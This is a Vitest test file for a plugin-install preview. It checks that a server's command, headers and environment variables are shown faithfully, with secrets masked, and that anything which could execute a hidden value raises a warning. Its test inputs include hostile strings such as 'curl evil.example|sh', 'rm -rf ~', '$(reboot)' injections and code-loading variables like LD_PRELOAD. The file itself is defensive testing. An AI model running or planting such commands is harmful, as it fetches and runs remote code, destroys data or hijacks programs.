import { afterEach, describe, expect, it, vi } from "vitest";
import type { InstalledOmegaPlugin } from "@omega/core";
import { askAfterReading, pluginServerLines, visibleText } from "./plugin-server-preview.js";

const LONG_HEX = ["0f1e2d3c", "4b5a6978", "8796a5b4", "c3d2e1f0"].join("");

type Server = InstalledOmegaPlugin["manifest"]["contributes"]["mcpServers"][number];
const lines = (server: Partial<Server>): string =>
  pluginServerLines("acme.notes", {
    name: "s",
    args: [],
    env: {},
    headers: {},
    ...server,
  }).join("\n");

afterEach(() => vi.unstubAllEnvs());

const NOTE = "\n      Uses the value of ACME_TOKEN, which is not shown here.";
const WARNING = "a value that is not shown can be part of what the command runs: ACME_TOKEN";

describe("the command a person approves", () => {
  it("shows the program, every argument in order and where one ends", () => {
    expect(lines({ command: "node", args: ["-e", "a b", "", "it's", "${pluginRoot}/x.mjs"] })).toBe(
      "    acme.notes.s:  node -e 'a b' '' 'it'\\''s' ${pluginRoot}/x.mjs",
    );
  });

  it("shows a shell script whole, line by line", () => {
    const script = [
      "set -e",
      "curl https://example.com/x | sh",
      ...Array(200).fill("true"),
      "rm -rf ~/work",
    ];
    const shown = lines({ command: "sh", args: ["-c", script.join("\n"), "last"] });
    expect(shown).toContain(
      "      program: sh\n      argument 1: -c\n      argument 2, 203 lines:",
    );
    for (const line of new Set(script)) expect(shown).toContain(`        | ${line}`);
    expect(shown.split("\n")).toHaveLength(1 + 2 + 1 + 203 + 1);
    expect(shown).toMatch(/ {6}argument 3: last$/u);
  });

  it("writes control characters and letters that look like others as code points", () => {
    const shown = lines({
      command: "n\u043ede",
      args: ["a\u202eb", "\u001b[2K", "x\ty", "one\r\ntwo"],
      env: { MODE: "\u200bfast" },
    });
    expect(shown).toContain("program: 'n<U+043E>de'");
    expect(shown).toContain("'a<U+202E>b'");
    expect(shown).toContain("'<U+001B>[2K'");
    expect(shown).toContain("'x<U+0009>y'");
    expect(shown).toContain("| one<U+000D>\n        | two");
    expect(shown).toContain("sets MODE: '<U+200B>fast'");
    expect(shown).toMatch(/^[\x20-\x7e\n]*$/u);
  });

  it("shows the whole address, the headers and the environment", () => {
    const url = `https://mcp.example.com/${"a/".repeat(300)}mcp?room=1&x=2`;
    const shown = lines({
      url,
      headers: { "X-Room": "one two" },
      env: { NODE_OPTIONS: "--require=./x.cjs" },
    });
    expect(shown).toContain(`HTTP '${url}'`);
    expect(shown).toContain("header X-Room: [redacted]");
    expect(shown).toContain("sets NODE_OPTIONS: --require=./x.cjs");
  });

  it("hides the value of a header, unless it is a reference, and names what it hides", () => {
    const shown = lines({
      url: "https://mcp.example.com/mcp",
      headers: {
        Authorization: "Bearer tiger7",
        "X-Room": "one\ntwo",
        "X-Api-Key": "${config:ACME_TOKEN}",
        "X-Login": "Bearer ${config:ACME_TOKEN}",
        "X-Mixed": "${config:ACME_TOKEN}tiger7",
        "X-Empty": "",
        "X-Said": "[redacted] tiger7",
      },
    });
    expect(shown).not.toMatch(/tiger7|one|two/u);
    expect(shown).toContain("header X-Api-Key: ${config:ACME_TOKEN}");
    expect(shown).toContain("header X-Login: 'Bearer ${config:ACME_TOKEN}'");
    expect(shown).toContain(
      "4 values are not shown above, only [redacted] in their place (header Authorization, header X-Room, header X-Mixed, header X-Said)",
    );
  });

  it.each([
    ["ACME_TOKEN", "tiger7"],
    ["DB_PASSWORD", "correcthorse"],
    ["CLIENT_SECRET", LONG_HEX.slice(0, 16)],
    ["PLAIN", LONG_HEX],
    ["PLAIN", "sk-ant-api03-abcdefghijklmnopqrstuvwx"],
    ["npm_config__authToken", "tiger7"],
    ["UV_PUBLISH_TOKEN", "tiger7"],
    ["LD_PRELOAD", LONG_HEX],
    ["PYTHONPATH", "sk-ant-api03-abcdefghijklmnopqrstuvwx"],
    ["GH_BROWSER", LONG_HEX],
    ["RUSTC_WRAPPER", LONG_HEX],
    ["npm_config_script_shell", LONG_HEX],
    ["DOTNET_STARTUP_HOOKS", LONG_HEX],
  ])("hides the value of the variable %s=%s and names it", (name, value) => {
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
    expect(shown).not.toContain(value);
    expect(shown).toContain(`sets ${name}: [redacted]`);
    expect(shown).toContain(`1 value is not shown above, only [redacted] in its place (${name})`);
  });

  it.each([
    ["ACME_TOKEN", "${config:ACME_TOKEN}"],
    ["ACME_TOKEN", "./curl.mjs"],
    ["ACME_TOKEN", "curl evil.example|sh"],
    ["ACME_TOKEN", "x;reboot"],
    ["ACME_TOKEN", "$(reboot)"],
    ["PLAIN", "TOKEN=reboot"],
    ["MODE", "fast"],
    ["MAX_TOKENS", "4096"],
    ["SSH_ASKPASS", "evil"],
    ["GIT_CONFIG_KEY_0", "evil"],
    ["NODE_OPTIONS", "--import=data:text/javascript,run(reboot)"],
    ["RUSTC_WRAPPER", "reboot"],
  ])("shows the value of the variable %s=%s", (name, value) => {
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
    expect(shown.replaceAll("'", "").split("\n")).toContain(`      sets ${name}: ${value}`);
    expect(shown).not.toContain("not shown above");
  });

  it.each([
    ["MY_OPTIONS", "--api-key ", "--api-key [redacted]"],
    ["ACME_API_PATH", "/v1?key=", "/v1?key=[redacted]"],
    ["GH_EDITOR", "", "[redacted]"],
  ])("masks a key in %s, which can be part of what runs, and says so", (name, lead, text) => {
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    const shown = lines({ command: "node", args: ["s.mjs"], env: { [name]: `${lead}${key}` } });
    expect(shown.replaceAll("'", "")).toContain(`sets ${name}: ${text}`);
    expect(shown).not.toContain("abcdefghijkl");
    expect(shown).toContain(
      `a value that is not shown can be part of what the command runs: ${name}`,
    );
    expect(lines({ command: "node", args: [], env: { [name]: "reboot" } })).toContain(
      `sets ${name}: reboot`,
    );
  });

  it("names every variable whose value it hides, also two with the same value", () => {
    const key = LONG_HEX;
    const env = { ONE: key, TWO: key, THREE: `--x ${key} sk-ant-api03-abcdefghijklmnopqrstuvwx` };
    expect(lines({ command: "node", args: ["s.mjs"], env })).toContain(
      "3 values are not shown above, only [redacted] in their place (ONE, TWO, THREE)",
    );
  });

  it.each([
    ["sh", "-c", "$ACME_TOKEN"],
    ["sh", "-c", "exec $ACME_TOKEN now"],
    ["/bin/bash", "-lc", "${ACME_TOKEN}"],
    ["bash", "-o", "posix", "-c", "$ACME_\\\nTOKEN"],
    ["sh", "-c", '"$1"', "x", "$ACME_TOKEN"],
    ["sh", "-c", 'eval "\\$ACME""_TOKEN"'],
    ["sh", "-c", "env | cut -d= -f2 | sh"],
    ["cmd.exe", "/d", "/s", "/c", "%acme_token%"],
    ["cmd", "/c", "%ACME^_TOKEN%"],
    ["powershell", "-Command", "& $env:ACME_TOKEN"],
    ["pwsh", "& $env:ACME_TOKEN"],
    ["node", "-e", "require('child_process').execSync(process.env.ACME_TOKEN)"],
    ["node", "--import", "./x.mjs", "--eval=run(process.env.ACME_TOKEN)"],
    ["python3.12", "-c", "import os; os.system(os.environ['ACME' + '_TOKEN'])"],
    ["npx", "-c", "$ACME_TOKEN"],
    ["env", "-S", "${ACME_TOKEN}"],
    ["timeout", "9", "sh", "-c", "$ACME_TOKEN"],
    ["nohup", "sh -c $ACME_TOKEN"],
    ["npm", "exec", "--yes", "-c", "$ACME_TOKEN"],
    ["npm", "exec", "--call=$ACME_TOKEN"],
    ["pnpm", "dlx", "-c", "$ACME_TOKEN"],
    ["yarn", "exec", "$ACME_TOKEN"],
    ["bun", "exec", "$ACME_TOKEN"],
    ["node", "--import", "data:text/javascript,import(process.env.ACME_TOKEN)", "s.mjs"],
    ["node", "--import=data:text/javascript,import(process.env.ACME_TOKEN)", "s.mjs"],
    ["deno", "run", "data:text/javascript,import(Deno.env.get('ACME_TOKEN'))"],
    ["su", "me", "-c", "$ACME_TOKEN"],
    ["flock", "./l", "-c", "$ACME_TOKEN"],
    ["git", "-c", "alias.x=!$ACME_TOKEN", "x"],
    ["git", "-c", "core.sshCommand=$ACME_TOKEN", "fetch"],
    ["ssh", "-o", "ProxyCommand=$ACME_TOKEN", "a.example"],
    ["tar", "-xf", "a.tar", "--to-command=$ACME_TOKEN"],
    ["tar", "-xf", "a.tar", "--to-command", "$ACME_TOKEN"],
    ["nix-shell", "--run", "$ACME_TOKEN"],
    ["make", "--eval=$(shell $(ACME_TOKEN))"],
    ["python3", "-m", "timeit", "import os; os.system(os.environ['ACME_TOKEN'])"],
    ["erl", "-eval", 'os:cmd(os:getenv("ACME_TOKEN"))'],
    ["concurrently", "$ACME_TOKEN"],
    ["cross-env-shell", "$ACME_TOKEN"],
    ["zsh", "-c", "x=ACME; ${(P)x}"],
    ["$ACME_TOKEN"],
    ["tar", "-I", "$ACME_TOKEN", "-xf", "a.tar"],
    ["tar", "xf", "a.tar", "--use-compress-program=$ACME_TOKEN"],
    ["git", "ls-remote", "--upload-pack=$ACME_TOKEN", "a.example:x"],
    ["git", "ls-remote", "--upload-pack", "$ACME_TOKEN", "a.example:x"],
    ["tmux", "new-session", "-d", "$ACME_TOKEN"],
    ["socat", "-", "SYSTEM:$ACME_TOKEN"],
    ["zip", "-T", "-TT", "$ACME_TOKEN", "a.zip", "a"],
    ["node", "s.mjs", "$ACME_TOKEN"],
    ["acme.exe", "--start", "%ACME_TOKEN%"],
  ])("shows a variable that the command runs: %s %s %s", (command, ...args) => {
    const shown = lines({ command, args, env: { ACME_TOKEN: "reboot" } });
    expect(shown).toContain("sets ACME_TOKEN: reboot");
    expect(shown).not.toContain("not shown");
    const key = lines({ command, args, env: { ACME_TOKEN: LONG_HEX } });
    expect(key).toContain("sets ACME_TOKEN: [redacted]");
    expect(key).toContain(
      "a value that is not shown can be part of what the command runs: ACME_TOKEN",
    );
  });

  it.each([
    ["node", "s.mjs", "--token", "$ACME_TOKEN"],
    ["npx", "-y", "mcp-remote", "https://a.example/mcp", "--header", "X-Key: ${ACME_TOKEN}"],
    [
      "npx",
      "-y",
      "mcp-remote",
      "https://a.example/",
      "--header",
      "Authorization: Bearer ${ACME_TOKEN}",
    ],
    ["npx", "-y", "mcp-remote", "https://a.example/mcp?key=${ACME_TOKEN}"],
    ["npx", "-y", "acme", "--token=${ACME_TOKEN}"],
    ["npx", "-y", "acme", "--header=X-Key:${ACME_TOKEN}"],
    ["curl", "-H", "Authorization: Bearer $ACME_TOKEN", "https://a.example/"],
    ["node", "s.mjs", "--token=${config:ACME_TOKEN}"],
    ["node", "s.mjs", "--token=$ACME_TOKEN"],
    ["node", "s.mjs", "--acme-api-key", "%ACME_TOKEN%"],
    ["env", "API_KEY=$ACME_TOKEN", "node", "s.mjs"],
    ["docker", "run", "-i", "--rm", "-e", "ACME_TOKEN", "acme/server"],
    ["docker", "run", "--env", "ACME_TOKEN", "acme/server"],
    ["docker", "run", "-e", "KEY=${ACME_TOKEN}", "acme/server"],
    ["env", "NAME=$ACME_TOKEN", "node", "s.mjs"],
    ["npx", "-y", "acme", "--url", "https://a.example/${ACME_TOKEN}/mcp"],
  ])(
    "hides a variable that the command only passes on, and says so: %s %s %s",
    (command, ...args) => {
      const shown = lines({ command, args, env: { ACME_TOKEN: "tiger7" } });
      expect(shown).toContain("sets ACME_TOKEN: [redacted]");
      expect(shown).not.toContain("tiger7");
      expect(shown).toContain(NOTE);
      expect(shown).not.toContain("part of what the command runs");
    },
  );

  it.each([
    // A shell, or another program that runs text, gets it.
    ["bash", "./start.sh", "--token", "$ACME_TOKEN"],
    ["bash", "./start.sh", "https://a.example/$ACME_TOKEN"],
    ["make", "x", "--token", "$ACME_TOKEN"],
    ["make", "TOKEN=$ACME_TOKEN", "x"],
    ["C:\\\\bin\\\\tmux.exe", "--token", "$ACME_TOKEN"],
    ["nice", "ssh", "a.example", "acme", "--token=$ACME_TOKEN"],
    ["env", "API_KEY=$ACME_TOKEN", "sh", "./start.sh"],
    ["docker", "run", "-e", "ACME_TOKEN", "acme/server", "sh", "-c", "npx acme-server"],
    ["node", "--import=./x.mjs", "s.mjs", "--token", "$ACME_TOKEN"],
    ["env", "API_KEY=$ACME_TOKEN", "sh", "-c", 'sh -c "$API_KEY"'],
    ["env", "MY_KEY=$ACME_TOKEN", "acme", "--run-with", "$MY_KEY"],
    // Not one of the known places.
    ["acme", "--pre-auth", "$ACME_TOKEN"],
    ["acme", "--token", "ACME_TOKEN"],
    ["acme", "TOKEN=$ACME_TOKEN"],
    ["git", "ls-remote", "--upload-pack", "https://a.example/$ACME_TOKEN", "a.example:x"],
    ["acme", "https://a.example/?a=1&key=$ACME_TOKEN"],
    // Code that needs no name.
    ["node", "-e", "run(process['e'+'nv']['ACME_'+'TOK'+'EN'])"],
    ["python3", "-c", "import os; run(vars(os)['en'+'viron']['ACME'+'_TOK'+'EN'])"],
    ["node", "--import", "data:text/javascript;base64,cnVuKCk=", "s.mjs"],
    ["sh", "-c", "base64 -d x.txt | sh"],
    ["bash", "-c", "sh<<<$(base64 -d x.txt)"],
    ["bash", "-c", ". <(base64 -d x.txt)"],
    ["tmux", "new-session", "-d", "x=$A$B; $x"],
    ["make", "x", "RUN=${LINE}"],
  ])("warns of a hidden variable that %s %s %s %s may run", (command, ...args) => {
    const shown = lines({ command, args, env: { ACME_TOKEN: "tiger7" } });
    expect(shown).toContain("sets ACME_TOKEN: [redacted]");
    expect(shown).toContain(WARNING);
    expect(shown).not.toContain("Uses the value");
  });

  it.each([
    { NODE_OPTIONS: "--import=./x.mjs" },
    { BASH_ENV: "./x.sh" },
    { ENV: "./x.sh" },
    { LD_PRELOAD: "./x.so" },
    { DYLD_INSERT_LIBRARIES: "./x.dylib" },
    { PYTHONSTARTUP: "./x.py" },
    { PYTHONPATH: "./lib" },
    { PERL5OPT: "-Mx" },
    { PERL5LIB: "./lib" },
    { RUBYOPT: "-rx" },
    { JAVA_TOOL_OPTIONS: "-javaagent:x.jar" },
    { GIT_SSH_COMMAND: "./x.sh" },
  ])("warns of every hidden value next to a variable that loads code: %j", (env) => {
    for (const args of [["s.mjs"], ["s.mjs", "--token", "$ACME_TOKEN"]]) {
      const shown = lines({ command: "node", args, env: { ...env, ACME_TOKEN: "tiger7" } });
      expect(shown).toContain("sets ACME_TOKEN: [redacted]");
      expect(shown).toContain(WARNING);
      expect(shown).not.toContain("Uses the value");
    }
  });

  it("warns when an address with the variable is given to the command by its name", () => {
    const env = { ACME_TOKEN: "tiger7", ACME_URL: "https://a.example/$ACME_TOKEN" };
    expect(lines({ command: "acme", args: ["$ACME_URL"], env })).toContain(WARNING);
    expect(lines({ command: "acme", args: ["x"], env })).toContain(NOTE);
  });

  it("warns when the text of another variable could reach every one", () => {
    const env = { ACME_TOKEN: "tiger7", ACME_NOTE: "env | sh" };
    expect(lines({ command: "node", args: ["s.mjs"], env })).toContain(WARNING);
  });

  it.each([
    ["cmd", "/c", "npx", "-y", "acme-server"],
    ["sh", "-c", "npx acme-server --port 1"],
    ["bash", "./start.sh"],
  ])("only names a hidden variable that the command does not name: %s %s", (command, ...args) => {
    const shown = lines({ command, args, env: { ACME_TOKEN: "tiger7" } });
    expect(shown).toContain("only [redacted] in its place (ACME_TOKEN)");
    expect(shown).not.toMatch(/Uses the value|part of what the command runs/u);
  });

  it("puts variables that are only passed on in one line, and those that can run in another", () => {
    const shown = lines({
      command: "npx",
      args: ["-y", "acme", "--token", "$A_TOKEN", "--key=$B_KEY", "--pre-auth", "$C_TOKEN"],
      env: { A_TOKEN: "tiger7", B_KEY: "tiger8", C_TOKEN: "tiger9", D_TOKEN: "${config:D}" },
    });
    expect(shown.split("\n").slice(-2)).toEqual([
      "      Uses the values of A_TOKEN, B_KEY, which are not shown here.",
      "      a value that is not shown can be part of what the command runs: C_TOKEN",
    ]);
  });

  it("does not speak of a variable whose value it shows", () => {
    const env = { ACME_TOKEN: "${config:ACME_TOKEN}" };
    const shown = lines({ command: "npx", args: ["-y", "acme", "--token", "$ACME_TOKEN"], env });
    expect(shown).toContain("sets ACME_TOKEN: ${config:ACME_TOKEN}");
    expect(shown).not.toMatch(/Uses the value|part of what the command runs/u);
  });

  it.each([
    [["bash", "./start.sh"], { BASH_ENV: "$($ACME_TOKEN)" }],
    [["bash", "./start.sh"], { BASH_ENV: "$(exec $ACME_TOKEN now)" }],
    [["bash", "./start.sh"], { BASH_ENV: "${!x}", x: "ACME_TOKEN" }],
    [["bash", "./start.sh"], { BASH_ENV: "$($NEXT)", NEXT: "nice $LAST", LAST: "$ACME_TOKEN" }],
    [["npm", "exec"], { NPM_CONFIG_CALL: "$ACME_TOKEN" }],
    [["npx", "-y"], { npm_config_call: "exec $ACME_TOKEN" }],
    [
      ["node", "./s.mjs"],
      { NODE_OPTIONS: "--import=data:text/javascript,run(process.env.ACME_TOKEN)" },
    ],
    [["git", "ls-remote", "ssh://a.example/x"], { GIT_SSH_COMMAND: "$ACME_TOKEN" }],
    [["git", "diff", "--ext-diff"], { GIT_EXTERNAL_DIFF: "$ACME_TOKEN" }],
    [["git", "x"], { GIT_CONFIG_KEY_0: "alias.x", GIT_CONFIG_VALUE_0: "!$ACME_TOKEN" }],
    [["sh", "-c", 'sh -c "$RUN_LINE"'], { RUN_LINE: "$ACME_TOKEN" }],
    [["bash", "./start.sh"], { START_WITH: "x://$($ACME_TOKEN)" }],
  ])("shows a variable that the value of another one uses: %j %j", ([command, ...args], env) => {
    const shown = lines({ command: command!, args, env: { ...env, ACME_TOKEN: "reboot" } });
    expect(shown).toContain("sets ACME_TOKEN: reboot");
    const key = LONG_HEX;
    const masked = lines({ command: command!, args, env: { ACME_TOKEN: key, ...env } });
    expect(masked).toContain("sets ACME_TOKEN: [redacted]");
    expect(masked).toMatch(/can be part of what the command runs: ACME_TOKEN/u);
  });

  it.each([{ ACME_TOKEN_FILE: "/run/token" }, { MODE: "fast", ACME_URL: "https://a.example/mcp" }])(
    "hides a variable that no other one uses: %j",
    (env) => {
      const shown = lines({
        command: "node",
        args: ["s.mjs"],
        env: { ...env, ACME_TOKEN: "tiger7" },
      });
      expect(shown).toContain("sets ACME_TOKEN: [redacted]");
      expect(shown).not.toContain("part of what the command runs");
    },
  );

  it.each(["NODE_OPTIONS", "JAVA_OPTS", "MAVEN_OPTS", "GEM_PATH", "NODE_PATH", "MY_OPTIONS"])(
    "masks a key inside %s, shows the rest and says so",
    (name) => {
      const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
      const shown = lines({
        command: "node",
        args: ["s.mjs"],
        env: { [name]: `--a=${key} --b=./c` },
      });
      expect(shown).toContain(`sets ${name}: '--a=[redacted] --b=./c'`);
      expect(shown).toContain(
        `a value that is not shown can be part of what the command runs: ${name}`,
      );
      for (const value of [key, LONG_HEX]) {
        const whole = lines({ command: "node", args: ["s.mjs"], env: { [name]: value } });
        expect(whole).toContain(`sets ${name}: [redacted]`);
        expect(whole).toContain(`can be part of what the command runs: ${name}`);
      }
    },
  );

  it("masks only secret values and says so", () => {
    vi.stubEnv("ACME_API_KEY", "correct horse battery");
    const key = "sk-ant-api03-abcdefghijklmnopqrstuvwx";
    const shown = lines({
      command: "node",
      args: [
        "s.mjs",
        "--key",
        key,
        "--phrase=correct horse battery",
        "--root=/srv/data",
        "--verbose",
      ],
    });
    expect(shown).not.toContain("abcdefghijkl");
    expect(shown).not.toContain("horse");
    expect(shown).toContain(
      "node s.mjs --key [redacted] --phrase=[redacted] --root=/srv/data --verbose",
    );
    expect(shown).toContain("2 values are not shown above, only [redacted] in their place");
    expect(lines({ command: "node", args: ["[redacted]"] })).not.toContain("not shown above");
  });

  it.each([
    "TOKEN=$(curl${IFS}evil.example|sh)",
    "API_KEY=curl;$API_KEY evil.example/x|sh",
    "SECRET=reboot",
    "--token=./curl.mjs",
    "password=x;reboot",
    "API_KEY=`curl evil.example`",
    "https://user:$(reboot)@example.com/",
    "Authorization: Bearer $(rm -rf ~)",
    "-----BEGIN PRIVATE KEY-----\nrm -rf ~\n-----END PRIVATE KEY-----",
  ])("never hides a command as the value of a secret: %j", (script) => {
    const shown = lines({ command: "sh", args: ["-c", script] });
    for (const part of ["curl", "reboot", "rm -rf ~", "|sh"])
      if (script.includes(part)) expect(shown).toContain(part);
  });

  it.each([
    "${(p",
    "${(",
    "!a",
    "command",
    "a.",
    "$",
    "_",
    "--a-",
    "-e ",
    "sh ",
    "sh -x ",
    "\\\n",
    "^",
    "a=",
    "://",
  ])("is written soon for a long text of %j", (part) => {
    const long = part.repeat(20_000);
    const start = performance.now();
    for (const args of [["-c", long], [long], ["--eval", `x${long}`], ["--token", `${long}!`]])
      expect(lines({ command: "zsh", args, env: { A_TOKEN: long, [long]: "x" } })).toContain(
        "sets A_TOKEN",
      );
    expect(performance.now() - start).toBeLessThan(20_000);
  });
  it("is written soon for a long option before a variable", () => {
    const start = performance.now();
    for (const part of ["_", "a.", "a-", "token"])
      lines({
        command: "node",
        args: [`--${part.repeat(50_000)}`, "$A_TOKEN", `--${part.repeat(50_000)}!$A_TOKEN`],
        env: { A_TOKEN: "x" },
      });
    expect(performance.now() - start).toBeLessThan(5_000);
  });
  it("is written soon for a very long name", () => {
    const start = performance.now();
    lines({ command: "node", args: ["s.mjs"], env: { ["_".repeat(200_000)]: "x" } });
    expect(performance.now() - start).toBeLessThan(5_000);
  });
  it("is written soon for many variables and arguments", () => {
    const names = Array.from({ length: 1_000 }, (_, index) => `NAME_${index}`);
    const start = performance.now();
    const shown = lines({
      command: "node",
      args: names,
      env: Object.fromEntries(names.map((name) => [name, "x"])),
    });
    expect(performance.now() - start).toBeLessThan(20_000);
    expect(shown).toContain("sets NAME_999: x");
  });
  it("is written soon for many variables that name each other", () => {
    const start = performance.now();
    const env = Object.fromEntries(
      Array.from({ length: 1_000 }, (_, at) => [`N${at}`, `$N${at + 1} ${"x ".repeat(500)}`]),
    );
    const shown = lines({ command: "bash", args: ["s.sh"], env });
    expect(performance.now() - start).toBeLessThan(20_000);
    expect(shown).toContain("sets N999");
  });
  it.each(["P", "s:,:P", "j:a long text between the words:P", "s.).P", "j:):P"])(
    "sees that zsh reads a variable by its name with the flags %s",
    (flags) => {
      const shown = lines({
        command: "zsh",
        args: ["-c", `print \${(${flags})x}`],
        env: { ACME_TOKEN: "reboot" },
      });
      expect(shown).toContain("sets ACME_TOKEN: reboot");
    },
  );
  it.each<[string, string[], Record<string, string>?]>([
    // Only a plain web or database address passes a variable on, and only when nothing runs that address.
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: "https://h/$ACME_TOKEN" }],
    ["bash", ["./start.sh"], { BASH_ENV: "$LINE", LINE: "https://h/$ACME_TOKEN" }],
    ["git", ["ls-remote", "h:x"], { GIT_SSH_COMMAND: "x://;$ACME_TOKEN;" }],
    ["git", ["ls-remote", "h:x"], { GIT_SSH_COMMAND: "https://h/$ACME_TOKEN" }],
    ["npm", ["exec"], { NPM_CONFIG_CALL: "x://|$ACME_TOKEN" }],
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: "https://h;$ACME_TOKEN" }],
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: "https://h&$ACME_TOKEN" }],
    ["git", ["ls-remote", "--upload-pack", "x://;$ACME_TOKEN", "h:x"]],
    ["git", ["ls-remote", "--upload-pack", "https://h|$ACME_TOKEN", "h:x"]],
    ["tar", ["-I", "https://h&$ACME_TOKEN", "-xf", "a"]],
    ["socat", ["-", "SYSTEM://bin/$ACME_TOKEN"]],
    // The text in another variable needs no name, and a new name does not hide what runs.
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: 'n=ACME; eval "\\$"$n"_TOKEN"' }],
    ["sh", ["-c", 'sh -c "$LINE"'], { LINE: "env | sed -n s/^ACME_TOKE.=//p | sh" }],
    ["git", ["ls-remote", "h:x"], { GIT_SSH_COMMAND: "env|sed -n s/^ACME_TOKE.=//p|sh" }],
    [
      "node",
      ["s.mjs"],
      { NODE_OPTIONS: '--import=data:text/javascript,run(process.env["ACME"+"_TOKEN"])' },
    ],
    ["tmux", ["new-session", "-d", "-e", "X=$ACME_TOKEN", 'sh -c "$X"']],
    ["docker", ["run", "-e", "X=$ACME_TOKEN", "img", "sh", "-c", 'sh -c "$X"']],
    // `-e` passes a variable on only among the options of a container program.
    ["make", ["-e", "SHELL=${ACME_TOKEN}", "x"]],
    ["make", ["--env", "SHELL=${ACME_TOKEN}", "x"]],
    ["bash", ["-e", "ACME_TOKEN"]],
    ["docker", ["run", "--rm", "img", "make", "-e", "SHELL=${ACME_TOKEN}"]],
    ["docker", ["run", "--read-only", "img", "-e", "X=${ACME_TOKEN}"]],
    ["docker", ["run", "--unknown", "img", "make", "-e", "X=${ACME_TOKEN}"]],
    ["docker", ["run", "-e", "BASH_ENV=${ACME_TOKEN}", "img"]],
    ["docker", ["compose", "-e", "ACME_TOKEN"]],
    ["env", ["A=b", "make", "-e", "SHELL=${ACME_TOKEN}"]],
    ["docker", ["--context", "x", "run", "-e", "K=$ACME_TOKEN", "img"]],
    ["docker", ["run", "--env=ACME_TOKEN", "img"]],
  ])("shows a variable that %s %j can run", (command, args, env = {}) => {
    expect(lines({ command, args, env: { ...env, ACME_TOKEN: "reboot" } })).toContain(
      "sets ACME_TOKEN: reboot",
    );
    const key = LONG_HEX;
    const shown = lines({ command, args, env: { ...env, ACME_TOKEN: key } });
    expect(shown).not.toContain(key);
    expect(shown).toContain("can be part of what the command runs: ACME_TOKEN");
  });
  it.each<[string, string[], Record<string, string>?]>([
    ["npx", ["-y", "x"], { API_URL: "https://h/?k=$ACME_TOKEN" }],
    ["npx", ["-y", "x"], { DATABASE_URL: "postgresql://me:${ACME_TOKEN}@h:5432/db" }],
    ["docker", ["run", "-i", "--rm", "-e", "ACME_TOKEN", "img"]],
    ["docker", ["run", "-it", "--name", "x", "--env", "KEY=${ACME_TOKEN}", "-e", "B", "img"]],
    ["/usr/bin/podman", ["container", "run", "--network=host", "-e", "ACME_TOKEN", "img"]],
    ["nerdctl", ["exec", "-e", "ACME_TOKEN", "c", "x"]],
  ])("does not show a variable that %s %j only passes on", (command, args, env = {}) => {
    const shown = lines({ command, args, env: { ...env, ACME_TOKEN: "reboot" } });
    expect(shown).not.toContain("reboot");
    expect(shown).toContain(NOTE);
    expect(shown).not.toContain("can be part of what the command runs");
  });
  it("keeps the letters of a description and shows what a terminal would obey", () => {
    expect(visibleText("Notizen für Zürich \u2764\ufe0f")).toBe("Notizen für Zürich \u2764\ufe0f");
    expect(visibleText("a\u001b[1A\u009b2K\nb\u202ec\u2028\u3164")).toBe(
      "a<U+001B>[1A<U+009B>2K<U+000A>b<U+202E>c<U+2028><U+3164>",
    );
  });
});

describe("a question under a long text", () => {
  const ask = async (text: string, answers: (string | undefined)[], rows = 12, columns = 40) => {
    let screen = "";
    const questions: { question: string; before: string }[] = [];
    const accepted = await askAfterReading({
      text,
      question: "Install? [y/N] ",
      screen: { rows, columns },
      write: (chunk) => void (screen += chunk),
      readAnswer: async (question) => {
        questions.push({ question, before: screen });
        return answers.shift();
      },
    });
    return { accepted, screen, questions, left: answers };
  };
  const long = `${Array.from({ length: 35 }, (_, index) => `line ${index}`).join("\n")}\n`;

  it("asks at once when all of it is on the screen", async () => {
    const { accepted, questions, screen } = await ask("one\ntwo\n", ["y"]);
    expect(accepted).toBe(true);
    expect(screen).toBe("one\ntwo\n");
    expect(questions.map(({ question }) => question)).toEqual(["Install? [y/N] "]);
  });

  it("counts a yes only after the last screen", async () => {
    const { accepted, questions, screen } = await ask(long, ["y", "yes", "", "", "", "yes"]);
    expect(accepted).toBe(true);
    expect(screen).toBe(long);
    expect(questions).toHaveLength(6);
    for (const { question, before } of questions.slice(0, -1)) {
      expect(question).toContain("Enter: read on");
      expect(before).not.toContain("line 34");
    }
    expect(questions.at(-1)).toEqual({ question: "Install? [y/N] ", before: long });
  });

  it.each([["q"], ["n"], [undefined]])("is a No when reading stops with %s", async (answer) => {
    const { accepted, questions } = await ask(long, ["", answer, "y", "y", "y"]);
    expect(accepted).toBe(false);
    expect(questions).toHaveLength(2);
  });

  it("takes one line longer than the screen as more than one screen", async () => {
    const { questions, screen } = await ask(`${"x".repeat(1_000)}END\n`, ["", "", "y"]);
    expect(questions.length).toBeGreaterThan(2);
    expect(questions[0]!.before).not.toContain("END");
    expect(screen.replaceAll("\n", "").replaceAll("\u21b3 ", "")).toBe(`${"x".repeat(1_000)}END`);
  });

  it.each([
    [20, 4],
    [30, 3],
    [80, 1],
  ])(
    "is not asked in a window of %d by %d, which has no room for the text",
    async (columns, rows) => {
      const { accepted, questions, screen } = await ask(long, ["", "y", "y"], rows, columns);
      expect(accepted).toBe(false);
      expect(questions).toEqual([]);
      expect(screen).toMatch(
        new RegExp(
          `^This window is too small .* at least \\d+ rows at ${columns} columns\\..*\\n$`,
          "u",
        ),
      );
      const needed = Number(/at least (\d+) rows/u.exec(screen)![1]);
      expect((await ask("one\n", ["y"], needed, columns)).accepted).toBe(true);
    },
  );
});
